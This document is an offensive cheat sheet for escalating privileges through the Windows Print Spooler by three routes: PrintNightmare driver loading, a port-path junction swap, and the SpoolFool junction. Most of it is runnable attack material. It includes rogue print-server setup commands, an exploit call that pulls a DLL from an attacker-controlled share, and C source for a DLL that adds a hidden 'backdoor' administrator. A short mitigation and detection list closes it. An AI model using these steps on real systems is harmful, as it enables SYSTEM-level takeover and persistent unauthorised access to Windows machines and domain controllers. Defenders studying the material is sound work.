# Windows Print Spooler LPE

`spoolsv.exe` runs as `NT AUTHORITY\SYSTEM` by default on all Windows installs including DCs. Three TOCTOU-rooted primitives: DLL load via `AddPrinterDriverEx`, port path junction swap w/ shadow job replay, `SpoolDirectory` junction swap at reinitialization.

## Indicators

```powershell
Get-Service -Name Spooler
Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint" -Name RestrictDriverInstallationToAdministrators
Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint" -Name NoWarningNoElevationOnInstall
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Print\Printers\*" -Name SpoolDirectory -ErrorAction SilentlyContinue
systeminfo | findstr /B /C:"OS Version"
Get-PrinterPort | Select-Object Name, PrinterHostAddress
```

---

## Variant 1: AddPrinterDriverEx / Point and Print DLL Load (PrintNightmare)

`AddPrinterDriverEx` callable by non-admin users → Point and Print downloads drivers from attacker-controlled print server w/o privilege checks → DLLs loaded in SYSTEM context.

**Setup rogue print server:**
```powershell
$DriverUrl = "https://[driver-source]/LMUD1o40.cab"
Invoke-WebRequest -Uri $DriverUrl -OutFile ".\LMUD1o40.cab"
New-Item -Path ".\stagingdir\" -ItemType Directory | Out-Null
expand.exe ".\LMUD1o40.cab" -F:* ".\stagingdir" | Out-Null
pnputil.exe /add-driver ".\stagingdir\LMUD1o40.inf" /install
Add-PrinterDriver -Name "Lexmark Universal v2"
Add-Printer -Name "EvilPrinter" -DriverName "Lexmark Universal v2" -PortName "LPT1:" -Shared
Enable-NetFirewallRule -Group "@FirewallAPI.dll,-28502"
```

**Trigger on target:**
```python
python3 CVE-2021-1675.py 'DOMAIN/user:password@TARGET_IP' '\\ATTACKER_IP\share\evil.dll'
# OR: connect to \\ATTACKER_IP\EvilPrinter
```

Tools: `cube0x0/CVE-2021-1675`, `calebstewart/CVE-2021-1675`, Mimikatz `misc::printnightmare`.

**DLL payload:**
```c
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        system("net user backdoor Password123! /add");
        system("net localgroup administrators backdoor /add");
    }
    return TRUE;
}
```

**Cleanup:**
```powershell
Disable-NetFirewallRule -Group "@FirewallAPI.dll,-28502"
Remove-Printer -Name "EvilPrinter"
Restart-Service -Name "Spooler" -Force
Remove-PrinterDriver -Name "Lexmark Universal v2"
```

---

## Variant 2: Port Path TOCTOU via NTFS Junction + Shadow Job Files

Spooler validates port path at creation time but not when shadow job files processed as SYSTEM on restart.

```cmd
:: Step 1: Create writable dir + printer port pointing to file inside it
mkdir C:\Users\user\Desktop\temp_dir
:: Create port: C:\Users\user\Desktop\temp_dir\ualapi.dll (via Windows API)

:: Step 4: Replace dir with junction to System32
rmdir C:\Users\user\Desktop\temp_dir
mklink /j C:\Users\user\Desktop\temp_dir C:\Windows\System32
:: Port path now resolves to C:\Windows\System32\ualapi.dll
```

- Step 5: Pause printer, queue malicious DLL content as print job → shadow job file persisted
- Step 6: Restart Spooler → processes shadow job as SYSTEM → writes `ualapi.dll` to `C:\Windows\System32\`
- Step 7: `ualapi.dll` loaded by privileged processes on startup → SYSTEM exec

`ualapi.dll` = canonical phantom DLL — loaded by `spoolsv.exe`, doesn't exist by default on Windows 10.

---

## Variant 3: SpoolDirectory TOCTOU via Junction (SpoolFool)

`IsValidSpoolDirectory` validates `SpoolDirectory` at config time (`SetPrinterDataEx`). Directory created at Spooler reinitialization — TOCTOU window.

```powershell
# Windows 10/11: INTERACTIVE group has "Manage Server" → no elevation needed
Add-Printer -Name "SpoolFool" -DriverName "Generic / Text Only" -PortName "FILE:"

# Set SpoolDirectory to user-writable path
New-Item -ItemType Directory -Path "C:\spooldir"
# SetPrinterDataEx sets SpoolDirectory = "C:\spooldir\printers\" → validation passes

# After registry write, before reinitialization: convert parent to junction
cmd /c mklink /j C:\spooldir "C:\Windows\System32"

# Restart Spooler → creates C:\Windows\System32\printers\ w/ world-writable perms
```

World-writable `C:\Windows\System32\printers\` → DLL side-loading or other SYSTEM-loaded DLL replacement.

Note: if target dir already exists, Spooler doesn't set writable perms (only on creation).

---

## Validation

```powershell
net user backdoor
net localgroup administrators
Get-WinEvent -LogName "Microsoft-Windows-PrintService/Operational" | Where-Object { $_.Id -eq 316 } | Select-Object -First 5
Get-PrinterDriver | Format-List Name, InfPath, ConfigFile
Get-Service Spooler
```

---

## Key Takeaways

- Spooler enabled by default + runs as SYSTEM = high-value target on any Windows machine, especially DCs
- Three distinct TOCTOU paths: driver install via `AddPrinterDriverEx`, port path junction + shadow job replay, `SpoolDirectory` junction at reinitialization
- `AddPrinterDriverEx` requires only low-priv domain account + network access to Spooler RPC (MS-RPRN) — no local access needed
- Port/SpoolDirectory TOCTOU require local access + reboot or service restart
- Disable on servers w/o printing: `Set-Service -Name Spooler -StartupType Disabled`
- `RestrictDriverInstallationToAdministrators = 1` via Group Policy blocks Variant 1
- Detect: Spooler event ID 316, unexpected DLLs in spool drivers dir, junction creation in user-writable dirs adjacent to `%WINDIR%`, RPC connections to MS-RPRN from unusual sources
